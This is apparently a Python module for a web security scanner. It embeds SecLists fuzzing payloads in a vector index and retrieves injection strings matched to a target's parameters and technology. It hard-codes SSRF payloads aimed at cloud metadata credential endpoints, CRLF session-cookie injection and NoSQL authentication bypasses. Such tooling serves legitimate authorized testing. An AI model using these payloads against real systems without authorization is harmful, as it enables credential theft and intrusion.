"""
SecLists & DAST Payloads Vector RAG Engine
Embeds multi-class attack vectors from SecLists (SQLi, CMDi, LFI, XSS, SSTI, SSRF, XXE, NoSQLi)
into a dense vector space for sub-2ms context-aware payload retrieval matching
live target parameters, HTTP methods, WAF constraints, and detected technologies.
"""

import json
import logging
import os
import re
import time
from pathlib import Path
from typing import Any, Dict, List, Optional, Set, Tuple

import numpy as np
from fastembed import TextEmbedding

from config import config

logger = logging.getLogger("ai_asset_discovery.core.payload_rag")


class PayloadVectorRAG:
    """
    Production Context-Aware Payload Retrieval Engine.
    Enables targeted parameter fuzzing by retrieving the most potent evasion payloads
    from SecLists matching parameter names, application frameworks, and injection classes.
    """

    MODEL_NAME = "BAAI/bge-small-en-v1.5"

    def __init__(
        self,
        seclists_dir: Optional[Path] = None,
        vectors_path: Optional[Path] = None,
        metadata_path: Optional[Path] = None,
    ):
        self.seclists_dir = Path(seclists_dir or r"C:\Users\aditya.upadhya\Downloads\SecLists-master\SecLists-master")
        self.vectors_path = Path(vectors_path or "data/payload_vectors.npy")
        self.metadata_path = Path(metadata_path or "data/payload_metadata.json")
        self.vectors_path.parent.mkdir(parents=True, exist_ok=True)

        self._embedding_model: Optional[TextEmbedding] = None
        self.vectors: Optional[np.ndarray] = None
        self.metadata: List[Dict[str, Any]] = []
        self._load_index()

    @property
    def model(self) -> TextEmbedding:
        if self._embedding_model is None:
            logger.info(f"[*] Initializing FastEmbed ONNX model for Payloads ({self.MODEL_NAME})...")
            self._embedding_model = TextEmbedding(model_name=self.MODEL_NAME)
        return self._embedding_model

    def _load_index(self):
        """Loads cached vector index and metadata if available."""
        if self.vectors_path.is_file() and self.metadata_path.is_file():
            try:
                self.vectors = np.load(str(self.vectors_path))
                with open(self.metadata_path, "r", encoding="utf-8") as f:
                    self.metadata = json.load(f)
                logger.info(f"[+] Loaded Payload Vector Index: {len(self.metadata)} vectors ({self.vectors.shape})")
            except Exception as e:
                logger.warning(f"Failed to load cached payload vector index: {e}")
                self.vectors = None
                self.metadata = []

    def _collect_seclist_sources(self) -> List[Tuple[str, str, str, str, Path]]:
        """
        Gathers high-value attack vector files from SecLists across all vulnerability classes.
        Returns tuples: (vuln_type, sub_category, tech_stack, context, file_path)
        """
        fuzz_dir = self.seclists_dir / "Fuzzing"
        if not fuzz_dir.exists():
            return []

        sources: List[Tuple[str, str, str, str, Path]] = []

        # 1. SQL Injection
        sqli_dir = fuzz_dir / "Databases" / "SQLi"
        if sqli_dir.exists():
            for f in sqli_dir.glob("*.txt"):
                name = f.stem.lower()
                tech = "mysql" if "mysql" in name else ("mssql" if "mssql" in name else ("oracle" if "oracle" in name else "generic"))
                subcat = "blind" if "blind" in name else ("auth_bypass" if "bypass" in name else "error_based")
                sources.append(("sqli", subcat, tech, "parameter", f))

            risk_dir = sqli_dir / "sqlmap-risk-classified"
            if risk_dir.exists():
                for f in risk_dir.rglob("*.txt"):
                    sources.append(("sqli", f.parent.name.lower(), "generic", "parameter", f))

        # 2. Command Injection
        cmdi_files = [
            fuzz_dir / "command-injection-commix.txt",
            fuzz_dir / "UnixAttacks.fuzzdb.txt",
            fuzz_dir / "Windows-Attacks.fuzzdb.txt",
        ]
        for cf in cmdi_files:
            if cf.exists():
                tech = "windows" if "windows" in cf.name.lower() else "linux"
                sources.append(("cmdi", "command_execution", tech, "parameter", cf))

        # 3. Local File Inclusion & Directory Traversal
        lfi_dir = fuzz_dir / "LFI"
        if lfi_dir.exists():
            for f in lfi_dir.rglob("*.txt"):
                tech = "windows" if "windows" in str(f).lower() else ("linux" if "linux" in str(f).lower() else "generic")
                sources.append(("lfi", "traversal", tech, "path_param", f))

        # 4. Cross-Site Scripting (XSS)
        xss_dir = fuzz_dir / "XSS"
        if xss_dir.exists():
            for f in xss_dir.rglob("*.txt"):
                subcat = "polyglot" if "polyglot" in str(f).lower() else "bypass"
                sources.append(("xss", subcat, "web", "parameter", f))

        # 5. Server-Side Template Injection (SSTI)
        ssti_files = [
            fuzz_dir / "template-engines-expression.txt",
            fuzz_dir / "template-engines-special-vars.txt",
        ]
        for sf in ssti_files:
            if sf.exists():
                sources.append(("ssti", "template_eval", "jinja_twig_smarty", "parameter", sf))

        # 6. XML External Entity (XXE)
        xxe_files = [fuzz_dir / "XXE-Fuzzing.txt", fuzz_dir / "XML-FUZZ.txt"]
        for xf in xxe_files:
            if xf.exists():
                sources.append(("xxe", "entity_expansion", "xml_parser", "body", xf))

        # 7. JSON Injection & NoSQL
        json_fuzz = fuzz_dir / "JSON.Fuzzing.txt"
        if json_fuzz.exists():
            sources.append(("nosqli", "json_pollution", "nosql_json", "json_body", json_fuzz))

        # 8. LDAP & Format String
        ldap_fuzz = fuzz_dir / "LDAP.Fuzzing.txt"
        if ldap_fuzz.exists():
            sources.append(("ldap", "filter_bypass", "ldap", "parameter", ldap_fuzz))

        return sources

    def _get_curated_ssrf_and_nosql(self) -> List[Dict[str, Any]]:
        """Provides essential curated payloads for SSRF, CRLF, and NoSQL injection."""
        return [
            # SSRF Payloads
            {"vuln_type": "ssrf", "sub_category": "cloud_metadata", "tech_stack": "aws", "context": "url_param", "payload": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"},
            {"vuln_type": "ssrf", "sub_category": "cloud_metadata", "tech_stack": "gcp", "context": "url_param", "payload": "http://metadata.google.internal/computeMetadata/v1/?recursive=true"},
            {"vuln_type": "ssrf", "sub_category": "cloud_metadata", "tech_stack": "azure", "context": "url_param", "payload": "http://169.254.169.254/metadata/instance?api-version=2021-02-01"},
            {"vuln_type": "ssrf", "sub_category": "localhost_bypass", "tech_stack": "linux", "context": "url_param", "payload": "http://127.0.0.1:80/"},
            {"vuln_type": "ssrf", "sub_category": "localhost_bypass", "tech_stack": "linux", "context": "url_param", "payload": "http://localhost:8080/"},
            {"vuln_type": "ssrf", "sub_category": "ipv6_bypass", "tech_stack": "generic", "context": "url_param", "payload": "http://[::]:80/"},
            {"vuln_type": "ssrf", "sub_category": "decimal_ip_bypass", "tech_stack": "generic", "context": "url_param", "payload": "http://2130706433/"},
            {"vuln_type": "ssrf", "sub_category": "hex_ip_bypass", "tech_stack": "generic", "context": "url_param", "payload": "http://0x7f000001/"},
            # CRLF Injection
            {"vuln_type": "crlf", "sub_category": "header_injection", "tech_stack": "web", "context": "header", "payload": "%0d%0aSet-Cookie:admin_session=hijacked"},
            {"vuln_type": "crlf", "sub_category": "header_split", "tech_stack": "web", "context": "header", "payload": "%0d%0aContent-Length:0%0d%0a%0d%0aHTTP/1.1 200 OK"},
            # NoSQL Injection
            {"vuln_type": "nosqli", "sub_category": "auth_bypass", "tech_stack": "mongodb", "context": "json_body", "payload": '{"$gt": ""}'},
            {"vuln_type": "nosqli", "sub_category": "auth_bypass", "tech_stack": "mongodb", "context": "json_body", "payload": '{"$ne": null}'},
            {"vuln_type": "nosqli", "sub_category": "regex_bypass", "tech_stack": "mongodb", "context": "json_body", "payload": '{"$regex": "^admin"}'},
        ]

    def ingest_payloads(self, max_per_file: int = 150, force_reindex: bool = False) -> int:
        """
        Parses SecLists attack vector files, deduplicates, and embeds payload chunks.
        """
        if self.vectors is not None and len(self.metadata) > 0 and not force_reindex:
            logger.info(f"Payload vector index already populated ({len(self.metadata)} payloads). Set force_reindex=True to rebuild.")
            return len(self.metadata)

        print("[*] Collecting high-impact attack vector files from SecLists...")
        sources = self._collect_seclist_sources()
        print(f"[*] Found {len(sources)} payload source files across SecLists!")

        payload_records: List[Dict[str, Any]] = []
        seen_payloads: Set[str] = set()

        # Add curated items
        for cur in self._get_curated_ssrf_and_nosql():
            seen_payloads.add(cur["payload"])
            payload_records.append(cur)

        # Ingest from SecLists
        for vuln_type, subcat, tech, ctx, fpath in sources:
            try:
                with open(fpath, "r", encoding="utf-8", errors="ignore") as f:
                    lines = [line.strip() for line in f if line.strip() and not line.startswith("#")]

                # Sample diverse payloads up to max_per_file
                if len(lines) > max_per_file:
                    step = max(1, len(lines) // max_per_file)
                    sampled = lines[::step][:max_per_file]
                else:
                    sampled = lines

                for line in sampled:
                    if line not in seen_payloads and len(line) < 500:
                        seen_payloads.add(line)
                        payload_records.append({
                            "vuln_type": vuln_type,
                            "sub_category": subcat,
                            "tech_stack": tech,
                            "context": ctx,
                            "payload": line,
                            "source_file": fpath.name,
                        })
            except Exception as e:
                logger.debug(f"Skipping {fpath}: {e}")

        print(f"[*] Total unique attack payloads extracted: {len(payload_records)}")

        # Construct semantic passage for each payload
        chunks_list: List[str] = []
        for rec in payload_records:
            chunk = (
                f"Attack Class: {rec['vuln_type'].upper()} ({rec['sub_category']})\n"
                f"Target Technology: {rec['tech_stack']}\n"
                f"Injection Context: {rec['context']}\n"
                f"Exploitation Payload: {rec['payload']}"
            )
            chunks_list.append(chunk)

        print(f"[*] Generating FastEmbed vectors for {len(chunks_list)} payloads...")
        t0 = time.time()
        embeddings_gen = self.model.embed(chunks_list, batch_size=512)
        all_embeddings = list(embeddings_gen)

        vector_matrix = np.array(all_embeddings, dtype=np.float32)

        # L2 normalize
        norms = np.linalg.norm(vector_matrix, axis=1, keepdims=True)
        norms[norms == 0] = 1.0
        normalized_vectors = vector_matrix / norms

        dur = time.time() - t0
        print(f"[+] Finished payload embedding in {dur:.2f}s ({len(chunks_list)/dur:.1f} payloads/sec)!")

        # Persist vectors and metadata
        np.save(str(self.vectors_path), normalized_vectors)
        with open(self.metadata_path, "w", encoding="utf-8") as f:
            json.dump(payload_records, f, indent=2)

        self.vectors = normalized_vectors
        self.metadata = payload_records

        file_size_mb = self.vectors_path.stat().st_size / (1024 * 1024)
        print(f"[+] Persisted payload vector matrix to {self.vectors_path} ({file_size_mb:.2f} MB, shape: {self.vectors.shape})")
        print(f"[+] Persisted payload metadata catalog to {self.metadata_path} ({len(payload_records)} records)")
        return len(payload_records)

    def query_semantic(
        self,
        query_text: str,
        top_k: int = 15,
        vuln_type_filter: Optional[str] = None,
    ) -> List[Dict[str, Any]]:
        """
        Sub-2ms semantic retrieval across all indexed SecLists payloads.
        """
        if self.vectors is None or len(self.metadata) == 0:
            self.ingest_payloads(force_reindex=False)

        if self.vectors is None or len(self.metadata) == 0:
            return []

        query_emb = list(self.model.embed([query_text]))[0].astype(np.float32)
        q_norm = np.linalg.norm(query_emb)
        if q_norm > 0:
            query_emb = query_emb / q_norm

        similarities = self.vectors @ query_emb
        top_indices = np.argsort(-similarities)

        results: List[Dict[str, Any]] = []
        for idx in top_indices:
            meta = self.metadata[idx]
            if vuln_type_filter and meta.get("vuln_type") != vuln_type_filter.lower():
                continue
            item = dict(meta)
            item["similarity_score"] = round(float(similarities[idx]), 4)
            results.append(item)
            if len(results) >= top_k:
                break

        return results

    def get_targeted_payloads(
        self,
        vuln_type: str,
        parameter_name: str,
        tech_stack: Optional[str] = None,
        context: Optional[str] = None,
        limit: int = 10,
    ) -> List[str]:
        """
        High-level DAST fuzzing interface:
        Generates optimal injection payloads tailored for a parameter and tech stack.
        """
        tech = tech_stack or "Linux PHP Apache"
        ctx = context or "query_parameter"

        query = (
            f"Vulnerability Class: {vuln_type}\n"
            f"Injection Parameter: {parameter_name}\n"
            f"Target Environment: {tech}\n"
            f"Injection Context: {ctx}\n"
            f"Objective: High-probability exploit payload bypassing filters and executing payload."
        )

        hits = self.query_semantic(query, top_k=limit * 2, vuln_type_filter=vuln_type)
        payloads = [h["payload"] for h in hits]
        return payloads[:limit]


# Global Singleton
payload_vector_rag = PayloadVectorRAG()
